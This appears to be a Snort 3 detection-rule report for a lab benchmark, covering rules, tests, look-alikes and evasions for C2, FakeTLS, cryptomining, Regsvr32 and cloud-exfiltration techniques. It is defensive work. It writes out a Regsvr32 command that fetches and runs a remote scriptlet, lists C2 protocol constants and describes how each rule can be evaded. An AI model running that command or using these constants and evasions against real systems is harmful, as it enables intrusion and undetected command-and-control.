# snort-G3 — issue #91 batch 3, group G3 (Snort 3), blind rule writing

**Engine:** Snort 3.7.3.0 (image `snort-rule-generator/snort:3.7.3.0` 7a0cabd7a93c, arm64).
**Skill:** snort-rule-generator v1.9.0, run **unattended**: every gate took the recommended answer. No push, PR, commit or other git command anywhere.
**Where:** every engine, tshark and test run happened on the DGX (`dgx-spark-remote`) under `~/experiments/attack-us26-b3/rulegen/snort-G3/`, using the SRG clone at d6b1d86. Nothing ran on the Mac except file edits.
**Date:** 2026-12-06.

## Result
**11 alerting rules (+3 flowbits:noalert helpers, 14 rule lines) in 8 rule files. Every alerting rule printed `RESULT PASS` on the G3 lab traces.** Each rule is silent on its lab's same-protocol benign trace and on all 8 benign-noise traces. In the cross matrix (every rule against about 85 traces from the G1–G4 labs, the batch-2 samba-ad, forced-auth and loic traces, and benign-noise), no rule alerts on any trace other than its own technique's trace, with one exception: the Caldera beacon rule also fires on the other Caldera trace, as expected.
- 8 of 10 captures have a rule. **T1573.002 and T1585.001 have no rule** (reasons below).
- **Strong (tool-constant) rules:** T1041, T1104 and T1496.
- **Medium:** T1001.003 is a FakeTLS fixed-handshake chain (see its section for what was and was not tested on benign).
- **Weaker rules:** T1665 is a heuristic. T1218.010 covers only the cleartext variant, so it is expected to miss the TLS-labelled capture. T1537 and T1567.002 are **presence-only** SNI rules.
- sids used: 1091520–1091560 (from my range 1091520–1091589), rev 1.

## Fairness statement
- **Given (all I was told):** the 10 G3 capture names with their metadata line (group, capture, tactic, technique, sub, origin, attack, protocol, tool).
- **Looked at:**
  - ATT&CK pages fetched this run with `fetch_intel.py`: T1041, T1104, T1665, T1573, T1573.002, T1001.003, T1496, T1496.001, T1218.010, T1537, T1567.002, T1585.001, T1090.
  - Tool sources fetched this run at the commits the lab README pins: Sandcat `gocat/contact/api.go`; Covenant `DefaultHttpProfile.yaml`; Metasploit `uri_checksum.rb` and `reverse_http.rb`/`reverse_https.rb`; FakeTLS `server.go` and `client.c`; XMRig `Client.cpp`, `Platform.cpp` and `Platform_unix.cpp`.
  - The LOLBAS Regsvr32 page and RFC 6066.
  - ET Open `emerging-all.rules`, fetched this run from `rules.emergingthreats.net/open/snort-2.9.0/` and grepped as the detection-source search.
  - The G3 lab README and the G3 lab traces, which I dissected with tshark. Other groups' lab traces, batch-2 refresh traces and benign-noise were used only as negatives.
- **Not touched:** `~/datasets/`, any US26 or CSE-CIC-IDS2018 pcap or CSV, the paper's per-technique results, other writers' work dirs, rule files or reports of this batch, `lab/snort/G2` and `mmt-rules/`.
- **Constants:** nearly every constant comes from the fetched tool source, not from the lab bytes. The exceptions are stated in the rule comments and below: the 4-char URI case of 1091530 (the fetched `uri_checksum.rb` sets a minimum of 5, so 4 comes from the lab stager `/aaa9`); the hostname `onedrive.live.com` of 1091555 (from the capture metadata and lab README; the Microsoft endpoint page I fetched lists other OneDrive hosts); and `www.googleapis.com` of 1091560 (confirmed by the Google Drive upload guide, fetched this run). Where the lab reimplementation departs from the source, the rule follows the source and tolerates the lab. Examples: FakeTLS's all-zero randoms (the source uses `rand.Read`); XMRig's compact JSON (the lab adds spaces); Go's canonical header case (the lab sends lowercase `file:`). The rules do not key on lab-only markers: the zero randoms, `proxy.cdn.invalid`, the lab User-Agents and the lab cert.

## Lab method and provenance
- **Traces used:** the lab builders' G3 traces (`~/experiments/attack-us26-b3/traces/g3-*` and the lab `out/` dirs under `labs/G3/`). Provenance labels follow `lab/shared/G3/README.md`: all 10 attack traces are **reimplementation**, from the documented wire bytes of each tool at a pinned commit, with inert payloads. The 4 benign traces are **real** stdlib HTTP, TLS 1.2 and JSON-RPC traffic. No trace is **crafted**.
- **Extra trace (non-gating):** I made one, `lab/snort/G3/openssl-tls13-benign.pcap` (43.7 KB, sha256 6bc60444b314…, in `SHA256SUMS`). It is **real** traffic: OpenSSL 3.3.7 `s_server -tls1_3` with `s_client -tls1_3` (3 sessions) and default `s_client` (2 sessions) on loopback, captured with tcpdump in one alpine:3.20 container labelled `attack-us26-b3-snort-g3`. It is not a cyberlab capture and was used only as an extra look-alike for the FakeTLS chain.
- **Provenance checks:** test_rule.sh needs a `verify.json` beside each pcap. The `traces/g3-*` copies carry it as `<mode>.verify.json`, so I mirrored them in `rulegen/snort-G3/tr/` with `verify.json` = that file, unchanged. The benign-noise traces were passed from `~/experiments/attack-us26-b2/refresh/labs/benign-noise/out/`, which has the cyberlab `verify.json`. Their sha256 matches `refresh/traces/benign-noise/`.
- **Gating:** every --attack and --benign trace passed the provenance check (`lab capture, sha256 matches, cyberlab verify ok`). The 8 benign-noise traces were all passed as gating `--benign`.
- **HOME_NET:** every rule uses `any any`, so no HOME_NET or EXTERNAL_NET choice was needed. The 198.51.100.160/28 benign-noise convention therefore does not apply.
- **Checksum mode:** `--profiles rule-test` was run for 1091520 (g3-http-c2), 1091540 (g3-faketls), 1091545 (g3-xmrig-stratum) and 1091555 (g3-tls-c2). Every lab trace carries NIC-offload (bad) TCP checksums: under Snort's default `-k all` the rules give 0 alerts, under `-k none` they fire. The checksum-bad and pcapng copies give the same verdict as the originals, and pcapng is read correctly. **The benchmark must replay these rules with checksum mode none** (the test_rule.sh default, kept).
- **Multi-rule files:** a deliverable file holds every rule for its capture, but test_rule.sh accepts only one alerting rule per file. Each sid was therefore tested from a per-sid copy, `rulegen/snort-G3/rules-tested/<sid>.rules` on the DGX: the file's header plus that rule plus the file's noalert helpers.

## Per-technique results
Benign = the lab's same-protocol benign trace(s) + the 8 benign-noise traces (browser-cdn-burst, dns, internet-scan, rdp, smb, tls-retry-reset, tls-retry-reset-nat, win-keepalive), all gating.

| Capture | Rules (sid) | Provenance (attack trace) | Attack alerts | Benign alerts | Gate |
|---|---|---|---|---|---|
| T1041-Exfiltration_Over_C2_Channel-HTTP | 1091520 Sandcat beacon; 1091521 Sandcat payload pull | reimplementation, g3-http-c2/caldera.pcap | 2; 1 | 0 (g3-http-c2/benign) + 0/8 benign-noise | PASS, PASS |
| T1104-Multi-Stage_Channels | 1091525 Covenant cookie; 1091526 Covenant POST body | reimplementation, g3-http-c2/covenant.pcap | 3; 1 | 0 (g3-http-c2/benign) + 0/8 benign-noise | PASS, PASS (HTTP leg only; RDP leg not ruled on) |
| T1665-Hide_Infrastructure-HTTP | 1091530 (helper 1091531) MSF stager URI + octet-stream reply | reimplementation, g3-http-c2/msf-http.pcap | 3 | 0 (g3-http-c2/benign, http-delivery/benign-browse, caldera-http/http-browse) + 0/8 benign-noise | PASS (weak heuristic) |
| T1573.002-Encrypted_Channel-SSL | no rule | reimplementation, g3-tls-c2/msf-tls.pcap | — (0 from all rules) | — | no rule |
| T1001.003-Data_Obfuscation-TLS | 1091540 (helpers 1091542, 1091541) FakeTLS fixed handshake | reimplementation, g3-faketls/attack.pcap (v3 sha256 b88e47d059ed…; v2 082c3853bb55… and v1 aa1458ef9222… also 1 alert each) | 1 | 0 (g3-faketls/benign, g3-tls-c2/benign) + 0/8 benign-noise | PASS |
| T1496-Resource_Hijacking | 1091545 XMRig login agent; 1091546 CryptoNote share submit | reimplementation, g3-xmrig-stratum/attack.pcap | 1; 2 | 0 (g3-xmrig-stratum/benign) + 0/8 benign-noise | PASS, PASS |
| T1218.010-System_Binary_Proxy_Execution-TLS | 1091550 COM scriptlet in HTTP response | reimplementation, g3-http-c2/regsvr32.pcap (cleartext variant) | 2 | 0 (g3-http-c2/benign) + 0/8 benign-noise | PASS on the lab; expected miss on the TLS capture |
| T1537-Transfer_Data_to_Cloud_Account-TCP | 1091555 presence-only SNI onedrive.live.com | reimplementation, g3-tls-c2/cloud-onedrive.pcap | 3 | 0 (g3-tls-c2/benign, g3-faketls/benign) + 0/8 benign-noise | PASS (presence-only) |
| T1567.002-Exfiltration_over_Web_Service-TCP | 1091560 presence-only SNI www.googleapis.com | reimplementation, g3-tls-c2/cloud-gdrive.pcap | 3 | 0 (g3-tls-c2/benign, g3-faketls/benign) + 0/8 benign-noise | PASS (presence-only) |
| T1585.001-Establish_Accounts-TCP | no rule | reimplementation, g3-http-c2/social.pcap | — (0 from all rules) | — | no rule |

**Cross matrix (non-gating, all rules in one ruleset, `-k none`)**
- **Traces replayed:** every pcap under `~/experiments/attack-us26-b3/traces/` (G1 samba-ad and caldera-http; G2 smtp-delivery and http-delivery; G3; and the G4 dns, ftp, ncexfil, scan, snmp, ssh and tftp labs), the 8 benign-noise traces, and `attack-us26-b2/refresh/traces/{samba-ad,forced-auth,loic}`.
- **Alerts:** only on g3 caldera (1091520 ×2, 1091521 ×1), covenant (1091525 ×3, 1091526 ×1), msf-http (1091530 ×3), regsvr32 (1091550 ×2), faketls/attack (1091540 ×1), cloud-onedrive (1091555 ×3), cloud-gdrive (1091560 ×3), xmrig attack (1091545 ×1, 1091546 ×2), and **caldera-http/caldera-beacon.pcap (1091520 ×5)**, the G1 Caldera trace (T1087.002 over the Sandcat beacon). That cross-fire is correct behaviour: 1091520 is a Sandcat C2-beacon detector, not exfil-specific.
- **Silent everywhere else:** msf-tls, social, and every benign trace. The FakeTLS chain does not fire on msf-tls or any real-TLS trace. The URI-shape helper of 1091530 does not lead to an alert on any benign HTTP trace.

## How the attack works and how the rule detects it

### Rules 1091520 and 1091521 — T1041 Exfiltration over the C2 channel (Caldera Sandcat, HTTP)

**Attack.** The MITRE Caldera Sandcat agent talks to its C2 over HTTP. It beacons with `POST /beacon`, whose body is base64(JSON profile). It returns the output of each executed ability, including any collected data, inside the `results` array of the same base64-JSON beacon, so the stolen data leaves over the existing C2 channel. It pulls tool payloads with `POST /file/download`, carrying custom `file`, `platform` and `paw` headers.

**Signal.** Both are HTTP, client to server.
- 1091520: a POST whose URI is exactly `/beacon` (7 bytes) and whose client body starts with `eyJ` (base64 of `{"`) and contains only base64 characters.
- 1091521: a POST to exactly `/file/download` with the three request headers `file`, `platform` and `paw`, matched case-insensitively (Go canonicalises them to File/Platform/Paw).

Both shapes are hardcoded in Sandcat's `api.go` (`API_BEACON = "/beacon"`, `request()` base64-encodes the JSON, `GetPayloadBytes` sets the three headers). Browsers and common APIs do not send a bare /beacon base64-JSON POST or these custom headers.

**Rule logic.**
- 1091520: `alert http`, `flow:to_server,established`; `http_method` "POST"; `http_uri` "/beacon" depth 7 + `bufferlen:7`; `http_client_body` "eyJ" depth 3 (fast_pattern) + a pcre that the whole body is base64.
- 1091521: `http_method` POST; `http_uri` "/file/download" + `bufferlen:14`; three `http_header` pcres anchored at line start.
- No thresholds.
- Tested: 2 and 1 alerts on caldera.pcap. The second lab beacon carries a non-JSON body and is correctly not matched. 0 alerts on every benign trace.

**Look-alikes.** Telemetry or beacon SDKs that POST to `/beacon` with JSON (the browser Beacon API posts plain JSON, not base64). Any app whose base64-JSON POST happens to use exactly that path would match. No such traffic appeared in any benign trace.

**Evasions.**
- Caldera's other contacts (TCP, UDP, DNS, GitHub, Slack, HTML) and a reverse proxy that rewrites the path.
- Sandcat's `/file/upload` exfil (multipart with `X-Request-Id`/`X-Paw`): not covered, because the lab has no upload.
- HTTPS to the C2, which makes the HTTP buffers invisible.

**Sources.**
- Attack: https://github.com/mitre/sandcat/blob/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/contact/api.go — Sandcat HTTP contact: /beacon base64-JSON POST, results in the beacon, /file/download headers, /file/upload.
- Attack: https://attack.mitre.org/techniques/T1041/ — Exfiltration Over C2 Channel.
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open sid 2043217 "Golang/Sandcat Plugin Activity (POST)" (urilen 7, /beacon, body "eyJ" base64).

**References.**
- ATT&CK: T1041 https://attack.mitre.org/techniques/T1041/ — Exfiltration Over C2 Channel
- CVE: none found — searched: ATT&CK T1041 page, Sandcat source, ET Open

### Rules 1091525 and 1091526 — T1104 Multi-Stage Channels (Covenant Grunt default HTTP profile)

**Attack.** Covenant's stager downloads and starts a Grunt, the second stage, which then polls its HTTP listener with the DefaultHttpProfile. Every request carries the profile's User-Agent and a cookie `ASPSESSIONID={GUID}; SESSIONID=1552332971750`. Task output goes back as `POST` with body `i=a19ea23062db990386a3a478cb89d52e&data={DATA}&session=75db-99b1-25fe4e9afbe58696-320bea73`. The capture's metadata names RDP and Covenant. I assumed the C2 leg is Covenant's default HTTP listener, because the RDP session alone is ordinary RDP.

**Signal.** HTTP, client to server.
- 1091525: the Cookie holds `ASPSESSIONID=` and the literal `SESSIONID=1552332971750`.
- 1091526: the POST body starts with `i=a19ea23062db990386a3a478cb89d52e&data=` and holds `&session=75db-99b1-25fe4e9afbe58696-320bea73`.

Both values are constants of Covenant's shipped profile, so no real site sends that SESSIONID number or that i/session pair.

**Rule logic.**
- 1091525: `alert http`, `flow:to_server,established`; `http_cookie` "ASPSESSIONID=" and "SESSIONID=1552332971750" (fast_pattern). It fires on every Grunt request: 3 alerts on covenant.pcap.
- 1091526: `http_method` POST; `http_client_body` content depth 40 + session content. 1 alert.
- No thresholds. 0 alerts on every benign trace.

**Look-alikes.** Classic ASP sites set ASPSESSIONID cookies, but not with that SESSIONID constant. A form post with the same constant field values is implausible. Neither rule fired on any benign trace.

**Evasions.**
- An operator-edited profile (other cookie and form constants), or HTTPS listeners.
- Covenant's SMB or bridge listeners.
- The RDP leg of the dataset capture is not detected at all.

**Sources.**
- Attack: https://github.com/cobbr/Covenant/blob/15b1fad37f29affb75c4652566d0123c20d5afd9/Covenant/Data/Profiles/DefaultHttpProfile.yaml — default URLs, User-Agent, cookie and POST body constants.
- Attack: https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels.
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2027792 "Covenant Framework Default HTTP Beacon" (i= &data= &session= body) and 2027793.

**References.**
- ATT&CK: T1104 https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels
- CVE: none found — searched: ATT&CK T1104 page, Covenant profile, ET Open

### Rule 1091530 — T1665 Hide Infrastructure (Metasploit reverse_http stager behind a proxy)

**Attack.** The C2 handler (Metasploit reverse_http) sits behind an HTTP redirector or proxy, so the victim only ever talks to the front host. The Meterpreter stager checks in with a GET to a random base64url URI. Its Rex checksum8 picks the mode (INITW = 92); the length is 4–5 characters for the short form, or 27–128 with an embedded UUID. The handler replies with the stage as `Content-Type: application/octet-stream`.

**Signal.** HTTP, on one flow. The client sends a GET whose whole URI is a single segment of 4–5 or 27–128 base64url characters. Then the server answers with `Content-Type: application/octet-stream`. The lengths come from `uri_checksum.rb` (`URI_CHECKSUM_MIN_LEN`, UUID length, `CONN_MAX_LEN`) and the octet-stream reply from `reverse_http.rb`. It is only moderately distinctive: short page paths normally return HTML, and binary downloads usually carry a file name. **Weak:** Snort cannot compute the checksum8 that really identifies Metasploit.

**Rule logic.**
- Helper 1091531 (`flowbits:noalert`): `http_method` GET, `http_uri` pcre `^/(?:[A-Za-z0-9_-]{4,5}|[A-Za-z0-9_-]{27,128})/?$` → set `us26.msf.init`.
- 1091530: `flow:to_client`, `flowbits:isset`, `http_header:field content-type` "application/octet-stream".
- No thresholds.
- The rule does not use the `Via`/`X-Forwarded-For` headers a proxy adds, so it works on either leg.
- URI lengths: 5 and 27–128 are from the fetched sources (`URI_CHECKSUM_MIN_LEN = 5`; `uuid.rb` `UriLength = 22`, so UUID URIs are at least 27 long; `URI_CHECKSUM_CONN_MAX_LEN = 128`). **The 4-char case is taken from the lab stager `/aaa9`:** the fetched `generate_uri_checksum` refuses lengths below 5.
- Tested: 3 alerts on msf-http.pcap. Run as an alerting rule, the URI-shape helper 1091531 also gave 0 alerts on every benign HTTP trace (g3-http-c2/benign, http-delivery/benign-browse, caldera-http/http-browse, browser-cdn-burst). **So the content-type step never had to discriminate anything in testing.** Note too that the lab nginx answers `application/octet-stream` for extensionless paths, so on that server a benign `GET /docs` would alert.

**Look-alikes.** A short path such as `/blob` or `/a1b2`, or a long hash-named file served as octet-stream (CDN objects, update blobs without extension). The URI shape and response type reduce these but do not remove them. The flowbit is never cleared, so on a keep-alive or pooled proxy connection any later octet-stream reply after one matching GET alerts. That is why the rule is named weak.

**Evasions.**
- Malleable-C2 or HTTP profiles with path prefixes, extensions or other content types; reverse_https; stageless payloads that skip the octet-stream stage.
- A proxy that rewrites the URI or the content type.

**Sources.**
- Attack: https://github.com/rapid7/metasploit-framework/blob/e5ae2aa5121bcc419b131c3ed38cdbe8a6de7764/lib/rex/payloads/meterpreter/uri_checksum.rb — checksum8 URI modes (INITW 92) and URI lengths.
- Attack: https://github.com/rapid7/metasploit-framework/blob/e5ae2aa5121bcc419b131c3ed38cdbe8a6de7764/lib/msf/core/payload/uuid.rb — UriLength 22 (UUID part of stager URIs).
- Attack: https://github.com/rapid7/metasploit-framework/blob/master/lib/msf/core/handler/reverse_http.rb — handler stages with Content-Type application/octet-stream; random User-Agent default.
- Attack: https://attack.mitre.org/techniques/T1665/ — Hide Infrastructure.
- Detection: none found — searched: ET Open emerging-all.rules (checksum8, Meterpreter reverse_http stager URI)

**References.**
- ATT&CK: T1665 https://attack.mitre.org/techniques/T1665/ — Hide Infrastructure
- CVE: none found — searched: ATT&CK T1665 page, Metasploit source, ET Open

### Rule 1091540 — T1001.003 Protocol or Service Impersonation (FakeTLS)

**Attack.** FakeTLS (raykaryshyn) disguises an RC4-encrypted shell channel as TLS 1.3. The client sends a hand-built ClientHello: 32-byte session id, cipher list 1302/1303/1301 plus the renegotiation SCSV, and an SNI from a fixed list. The server answers with a fixed-layout ServerHello and `14 03 03 00 01 01`, then four "encrypted" records of hardcoded lengths filled with random bytes: 0x17, 0x343, 0x119, 0x45. No key exchange happens. Commands and replies then travel as `17 03 03` records encrypted with a static RC4 key.

**Signal.** TCP, three steps in one flow.
1. Client to server: a ClientHello with session-id length 0x20 and, at offset 76, the bytes `00 08 13 02 13 03 13 01 00 ff 01 00`, a TLS-1.3-only suite list with SCSV and null compression.
2. Server to client: a ServerHello `16 03 03 00 7a 02 00 00 76 03 03` with session id 0x20 and the fixed tail `13 02 00 00 2e 00 2b 00 02 03 04 00 33 00 24 00 1d 00 20`.
3. Server to client: a record header `17 03 03 03 43`, the hardcoded 835-byte fake Certificate record.

It is distinctive because a real server's encrypted certificate flight has the length of its certificate chain, which is rarely exactly 835 bytes, and browsers and common TLS stacks do not offer only the three TLS 1.3 suites.

**Rule logic.**
- Helper 1091542: `flow:to_server`, content checks at fixed offsets → set `us26.faketls.ch`.
- Helper 1091541: `flow:to_client`, isset ch + the fixed ServerHello layout at fixed offsets → set `us26.faketls.sh`.
- 1091540: `flow:to_client`, isset sh + content `|17 03 03 03 43|`.
- No thresholds.
- 1 alert on the lab attack trace. 0 on the lab real-TLS benign traces, msf-tls, the cloud traces and benign-noise.
- **What benign testing covers:**
  - No lab or benign-noise trace gets past step 1. They are all TLS 1.2, or TLS clients that offer TLS 1.2 suites too.
  - On my extra real OpenSSL 3.3.7 trace, step 1 does not match either: OpenSSL 3.3 `-tls1_3` sends `00 06 13 02 13 03 13 01`, without the SCSV FakeTLS copies.
  - To exercise steps 2 and 3 on benign traffic, I replayed a debug copy without the step-1 condition. Step 2 matched all 5 real OpenSSL TLS 1.3 sessions, so the ServerHello layout alone is not distinctive. Step 3 matched none: the real server's certificate record was 827 bytes against FakeTLS's 835. The other three record lengths (23, 281, 69) were identical.
  - So the chain's specificity rests on step 1 and on the exact 835 length. This is thinner than a tool constant, hence "medium".
- The lab's all-zero randoms are deliberately **not** used: the source fills them with `rand.Read`.

**Look-alikes.** A client offering exactly 1302/1303/1301 + SCSV with a 32-byte session id (OpenSSL 1.1.1-era `-tls1_3` clients), talking to a real TLS 1.3 server with AES-256-GCM, where **any** server record of exactly 835 bytes appears later in the flow: the certificate flight or any application-data record. Shown on real OpenSSL traffic: step 2 alone matches ordinary TLS 1.3 servers, which is why steps 1 and 2 are silent helpers.

**Evasions.**
- Any change to the fake record lengths, the cipher list or the session-id length.
- Coalesced server records still match, because the alert content is not depth-anchored. **Tested** on the regenerated FakeTLS trace, where the four server records arrive in one TCP segment (see "Re-test on the regenerated FakeTLS trace").
- Other FakeTLS families (e.g. ToneShell) are not covered.

**Sources.**
- Attack: https://github.com/raykaryshyn/FakeTLS/blob/a8895ce19251b648d2e215c9b960f34e03f7be2a/server.go — fixed ServerHello layout, fake record lengths 0x17/0x343/0x119/0x45, RC4 shell.
- Attack: https://github.com/raykaryshyn/FakeTLS/blob/a8895ce19251b648d2e215c9b960f34e03f7be2a/client.c — hand-built ClientHello (cipher list 1302/1303/1301/00ff, SNI list).
- Attack: https://attack.mitre.org/techniques/T1001/003/ — Protocol or Service Impersonation.
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2050597–2050600 ToneShell FakeTLS: another FakeTLS family, detected by fixed sizes as here.

**References.**
- ATT&CK: T1001.003 https://attack.mitre.org/techniques/T1001/003/ — Data Obfuscation: Protocol or Service Impersonation
- CVE: none found — searched: ATT&CK T1001.003 page, FakeTLS repository, ET Open

### Rules 1091545 and 1091546 — T1496 Resource Hijacking (XMRig cryptominer)

**Attack.** The adversary downloads and runs the XMRig Monero miner on the victim. XMRig connects to a pool and sends a JSON-RPC Stratum `login` with the wallet, the password and its agent string `XMRig/6.x (Linux x86_64) libuv/1.x ...` (version, OS and arch vary). It then submits shares (`submit` with job_id, an 8-hex nonce and a 64-hex result) and `keepalived` pings, burning the victim's CPU.

**Signal.** TCP, client to server, line-delimited JSON.
- 1091545: `"method":"login"` with `"agent":"XMRig/" followed by a version digit`.
- 1091546: `"method":"submit"` with `an 8-hex-digit "nonce"` and `a 64-hex-digit "result"`.

XMRig builds the agent in `createUserAgent()` and the login and submit objects in `Client.cpp`. The agent string names the miner. The nonce/result pair is the CryptoNote share format, not a general JSON-RPC shape.

**Rule logic.**
- `alert tcp any any -> any any`, `flow:to_server,established`.
- Contents `"agent"`, `XMRig/` (within 16), `"login"`, plus pcres that allow whitespace after `:`. XMRig's rapidjson writer emits compact JSON; the lab reimplementation adds spaces, and both are matched.
- 1091546 uses three pcres.
- No thresholds.
- 1 and 2 alerts on the attack trace. 0 on the generic JSON-RPC benign trace and benign-noise.

**Look-alikes.** Other legitimate miners (xmr-stak, SRBMiner) match 1091546 but not 1091545. Authorised mining is a policy question, hence classtype policy-violation. Generic JSON-RPC (ping, status, get_info, version) does not match.

**Evasions.**
- Stratum over TLS (`--tls`), which is common on pools. A custom `--user-agent` evades 1091545 but not 1091546.
- Mining proxies that rename methods, and Stratum v2 (binary).

**Sources.**
- Attack: https://github.com/xmrig/xmrig/blob/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/net/stratum/Client.cpp — login (login, pass, agent, rigid), submit (job_id, nonce, result) and keepalived requests.
- Attack: https://github.com/xmrig/xmrig/blob/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/kernel/Platform_unix.cpp — createUserAgent() "XMRig/VERSION (Linux ARCH) libuv/...".
- Attack: https://attack.mitre.org/techniques/T1496/001/ — Compute Hijacking.
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2017871 (Stratum subscribe/authorize) and 2024454-style "CoinMiner Known Malicious Stratum Authline".

**References.**
- ATT&CK: T1496.001 https://attack.mitre.org/techniques/T1496/001/ — Resource Hijacking: Compute Hijacking; T1496 https://attack.mitre.org/techniques/T1496/ — Resource Hijacking
- CVE: none found — searched: ATT&CK T1496 and T1496.001 pages, XMRig source, ET Open

### Rule 1091550 — T1218.010 Regsvr32 (remote COM scriptlet), cleartext variant

**Attack.** "Squiblydoo": the attacker runs `regsvr32 /s /n /u /i:http://host/file.sct scrobj.dll`. Regsvr32, a signed Windows binary, downloads a COM scriptlet, and scrobj.dll runs the JScript or VBScript inside it, bypassing application allow-lists. The capture's protocol column says **TLS**. Over HTTPS only the SNI is visible and nothing distinguishes the fetch, so this rule covers the cleartext-HTTP variant and is **expected to miss the TLS capture**.

**Signal.** HTTP, server to client: a response body containing `<scriptlet` followed by `<registration`, the COM scriptlet XML structure. It is distinctive because COM scriptlets are practically never served to clients except for this abuse.

**Rule logic.**
- `alert http`, `flow:to_client,established`; `file_data` "<scriptlet" (nocase, fast_pattern) then "<registration" (nocase, distance 0).
- No thresholds.
- 2 alerts on regsvr32.pcap (two fetches). 0 on every benign trace.

**Look-alikes.** Developers serving legacy .sct or .wsc components over HTTP (rare). Generic XML documents do not contain `<scriptlet` + `<registration`.

**Evasions.**
- **HTTPS**, the dataset's own variant, which the rule cannot see.
- Compression or chunking: these are normalised by `file_data`.
- Fetching the scriptlet by another LOLBin, or a scriptlet obfuscated with XML entities or comments between the tags.

**Sources.**
- Attack: https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/ — regsvr32 /i:URL scrobj.dll remote .SCT execution.
- Attack: https://attack.mitre.org/techniques/T1218/010/ — System Binary Proxy Execution: Regsvr32.
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2024551 "Likely Malicious Windows SCT Download" (Content-Type text/scriptlet).

**References.**
- ATT&CK: T1218.010 https://attack.mitre.org/techniques/T1218/010/ — System Binary Proxy Execution: Regsvr32
- CVE: none found — searched: ATT&CK T1218.010 page, LOLBAS, ET Open

### Rule 1091555 — T1537 Transfer Data to Cloud Account (OneDrive), presence-only

**Attack.** The adversary moves collected data to a OneDrive account they control, by sharing or syncing through the OneDrive web service over HTTPS. Only the TLS handshake is visible on the wire.

**Signal.** The hostname comes from the capture metadata and lab README. The Microsoft 365 endpoint page fetched this run lists www.onedrive.com and admin.onedrive.com, not this host. TLS, client to server: a ClientHello whose server_name extension holds exactly `onedrive.live.com`. It is matched with its RFC 6066 name-type and 2-byte length prefix `00 00 11`, so longer names that merely contain it do not match. **Not distinctive of an attack:** it is a presence-only rule. Benign OneDrive use has the same SNI. It is kept, named as such, because "TLS to a personal cloud-storage service" is an established policy alert class (ET POLICY 2014919/2014920 do the same for OneDrive) and the SNI is the only cleartext trace of this technique.

**Rule logic.**
- `alert tcp any any -> any any`, `flow:to_server,established`, `ssl_state:client_hello`.
- `|16 03|` depth 2; `|01|` at offset 5; `|00 00 11|onedrive.live.com` (nocase, fast_pattern).
- No thresholds.
- 3 alerts (3 sessions) on cloud-onedrive.pcap. 0 on the www.example.com benign traces and benign-noise.

**Look-alikes.** Every benign OneDrive web session: the rule does not tell them apart. Hosts merely containing the name do not match, thanks to the length prefix.

**Evasions.**
- Other OneDrive or SharePoint hosts (`*.sharepoint.com`, `api.onedrive.com`, `*.files.1drv.com`), ECH or ESNI, and domain fronting.
- The OneDrive sync client's other endpoints.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1537/ — Transfer Data to Cloud Account.
- Attack: https://www.rfc-editor.org/rfc/rfc6066.txt — server_name extension layout (name type 0, 2-byte length).
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open POLICY 2014919/2014920 "Microsoft Online Storage Client Hello ... Possible OneDrive".

**References.**
- ATT&CK: T1537 https://attack.mitre.org/techniques/T1537/ — Transfer Data to Cloud Account
- CVE: none found — searched: ATT&CK T1537 page, ET Open

### Rule 1091560 — T1567.002 Exfiltration to Cloud Storage (Google Drive), presence-only

**Attack.** The adversary uploads collected files from the host to Google Drive through the Drive REST API on `www.googleapis.com`, so the exfiltration hides inside ordinary HTTPS to Google.

**Signal.** TLS, client to server: a ClientHello with server_name exactly `www.googleapis.com` (length-prefixed `00 00 12`). **Not distinctive of an attack:** this is presence-only, and weaker than 1091555, because `www.googleapis.com` also serves many non-Drive Google APIs. The upload path is encrypted.

**Rule logic.**
- Same shape as 1091555, with content `|00 00 12|www.googleapis.com`.
- No thresholds.
- 3 alerts on cloud-gdrive.pcap. 0 on the benign traces and benign-noise (browser-cdn-burst included).

**Look-alikes.** Any Google API client (Drive, YouTube Data, Calendar and others) using www.googleapis.com. The rule does not tell them apart. Expect real-network noise.

**Evasions.**
- Other Drive hosts (`drive.google.com`, `content.googleapis.com`, `*.googleusercontent.com`) and HTTP/3 or QUIC (UDP 443, not inspected here).
- ECH or ESNI, and domain fronting.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1567/002/ — Exfiltration to Cloud Storage.
- Attack: https://developers.google.com/drive/api/guides/manage-uploads — Drive uploads use https://www.googleapis.com/upload/drive/v3/files.
- Attack: https://www.rfc-editor.org/rfc/rfc6066.txt — server_name extension layout.
- Detection: none found — searched: ET Open emerging-all.rules (googleapis.com, drive.google SNI rules)

**References.**
- ATT&CK: T1567.002 https://attack.mitre.org/techniques/T1567/002/ — Exfiltration Over Web Service: Exfiltration to Cloud Storage
- CVE: none found — searched: ATT&CK T1567.002 page, ET Open

## Re-test on the regenerated FakeTLS traces v2 and v3 (rule 1091540, rev 1 unchanged)
The lab builders regenerated g3-faketls/attack.pcap to fix a lab bug.
- **The fix:** FakeTLS server.go @a8895ce fills the ServerHello random, session id and key_share, and the four fixed-length records, with math/rand bytes; the old trace had zeros there. In the new trace the four server records are TCP-coalesced in frame 10.
- **Old trace:** sha256 aa1458ef9222dad5ab8f236afcc5375597702ab58f1c6e3005de2f0f654f458d (29 frames).
- **New trace:** sha256 082c3853bb55fe6ef2f265336166ca9bdb4fd512884101dc8178adf1f724b0e2 (23 frames), passed from the lab `out/` dir (cyberlab verify 8 checks ok).
- **Re-test:** test_rule.sh, same benign set as before: g3-faketls/benign, g3-tls-c2/benign and the 8 benign-noise traces gating, plus openssl-tls13-benign as --extra.
- **Result: RESULT PASS.** 1 alert on the new attack trace; 0 on every benign trace, including the extra.
